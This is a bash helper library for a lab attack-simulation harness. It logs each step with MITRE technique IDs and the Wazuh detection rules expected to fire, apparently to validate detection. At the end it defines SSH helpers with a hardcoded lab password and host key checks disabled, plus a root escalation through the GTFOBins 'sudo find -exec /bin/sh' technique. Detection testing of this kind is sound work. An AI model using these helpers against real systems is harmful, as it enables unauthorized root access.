#!/usr/bin/env bash
# Shared logging and execution helpers for Level 1 Attack Scenarios

TARGET_IP="${TARGET_IP:-192.168.122.4}"
DEVUSER="devuser"
DEVPASS="password123"
LOG_DIR="${HOME}/attacks/logs"
LAST_LOG="${LOG_DIR}/last_attack.json"
HISTORY_LOG="${LOG_DIR}/attack_history.jsonl"

mkdir -p "$LOG_DIR"

# Colors
C_RED='\033[1;31m'
C_GREEN='\033[1;32m'
C_YELLOW='\033[1;33m'
C_BLUE='\033[1;34m'
C_CYAN='\033[1;36m'
C_NC='\033[0m'

info_msg() {
  if [ "${QUIET_MODE:-0}" != "1" ]; then
    echo -e "${C_BLUE}[*]${C_NC} $*"
  fi
}

step_msg() {
  if [ "${QUIET_MODE:-0}" != "1" ]; then
    echo -e "${C_YELLOW}[+]${C_NC} $*"
  fi
}

cmd_msg() {
  if [ "${QUIET_MODE:-0}" != "1" ]; then
    echo -e "    ${C_CYAN}\$ CMD :${C_NC} $*"
  fi
}

out_msg() {
  local label="$1"
  local content="$2"
  if [ "${QUIET_MODE:-0}" != "1" ]; then
    if [ -n "$content" ]; then
      echo -e "    ${C_GREEN}↳ RET (${label}) :${C_NC}"
      echo "$content" | sed 's/^/      /'
    else
      echo -e "    ${C_RED}↳ RET (${label}) :${C_NC} (aucun retour / échec ou timeout)"
    fi
  fi
}

check_dependencies() {
  local missing=0
  local deps=("ssh" "sshpass" "nmap" "hydra" "curl" "nc" "python3" "timeout")
  for bin in "${deps[@]}"; do
    if ! command -v "$bin" >/dev/null 2>&1; then
      echo -e "${C_RED}[!] Dépendance manquante sur Kali : ${bin}${C_NC}"
      missing=1
    fi
  done

  if [ "$missing" -eq 1 ]; then
    echo -e "${C_YELLOW}[*] Pour installer les dépendances manquantes : sudo apt update && sudo apt install -y sshpass nmap hydra curl netcat-traditional${C_NC}"
    return 1
  fi
  return 0
}

ok_msg() {
  if [ "${QUIET_MODE:-0}" != "1" ]; then
    echo -e "${C_GREEN}[✓]${C_NC} $*"
  fi
}

init_attack_log() {
  check_dependencies || exit 1
  SCENARIO_ID="$1"
  SCENARIO_TITLE="$2"
  DIFFICULTY="$3"
  DESCRIPTION="$4"
  REMEDIATION="$5"
  START_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
  START_EPOCH=$(date +%s)
  STEPS_FILE=$(mktemp)

  info_msg "========================================================"
  info_msg "Scenario   : ${SCENARIO_ID} - ${SCENARIO_TITLE}"
  info_msg "Difficulty : ${DIFFICULTY}"
  info_msg "Target IP  : ${TARGET_IP}"
  info_msg "Start Time : ${START_TS}"
  info_msg "========================================================"
}

log_step() {
  local step_num="$1"
  local mitre="$2"
  local rules="$3"
  local summary="$4"
  local cmd_str="$5"
  local ts
  ts=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

  step_msg "Step ${step_num} [${mitre}] (Expected Wazuh Rules: ${rules}): ${summary}"
  cmd_msg "${cmd_str}"

  python3 - "$STEPS_FILE" "$step_num" "$ts" "$mitre" "$rules" "$summary" "$cmd_str" << 'PYEOF'
import json, sys
path, step_num, ts, mitre, rules, summary, cmd_str = sys.argv[1:8]
entry = {
    "step": int(step_num),
    "timestamp_utc": ts,
    "mitre": mitre,
    "expected_rules": [r.strip() for r in rules.split(",") if r.strip()],
    "summary": summary,
    "command": cmd_str
}
with open(path, "a", encoding="utf-8") as f:
    f.write(json.dumps(entry) + "\n")
PYEOF
}

finalize_attack_log() {
  local end_ts end_epoch
  end_ts=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
  end_epoch=$(date +%s)

  python3 - "$STEPS_FILE" "$LAST_LOG" "$HISTORY_LOG" \
    "$SCENARIO_ID" "$SCENARIO_TITLE" "$DIFFICULTY" "$DESCRIPTION" "$REMEDIATION" \
    "$TARGET_IP" "$START_TS" "$end_ts" "$START_EPOCH" "$end_epoch" << 'PYEOF'
import json, sys
(steps_file, last_log, history_log,
 sc_id, title, diff, desc, rem,
 target, start_ts, end_ts, start_ep, end_ep) = sys.argv[1:14]

steps = []
with open(steps_file, "r", encoding="utf-8") as f:
    for line in f:
        if line.strip():
            steps.append(json.loads(line))

doc = {
    "scenario_id": sc_id,
    "title": title,
    "difficulty": diff,
    "description": desc,
    "remediation": rem,
    "target_ip": target,
    "start_utc": start_ts,
    "end_utc": end_ts,
    "start_epoch": int(start_ep),
    "end_epoch": int(end_ep),
    "steps": steps
}

with open(last_log, "w", encoding="utf-8") as f:
    json.dump(doc, f, indent=2)

with open(history_log, "a", encoding="utf-8") as f:
    f.write(json.dumps(doc) + "\n")
PYEOF

  rm -f "$STEPS_FILE"
  ok_msg "Attack completed (${end_ts}). Ground-truth saved to ${LAST_LOG}"
}

# Execute a remote command as devuser on the target
remote_devuser() {
  sshpass -p "$DEVPASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "${DEVUSER}@${TARGET_IP}" "$@"
}

# Execute a remote command as root via the GTFOBins sudo find vulnerability
remote_gtfobins_root() {
  local root_cmd="$1"
  sshpass -p "$DEVPASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "${DEVUSER}@${TARGET_IP}" \
    "sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c $(printf '%q' "$root_cmd") \; -quit"
}

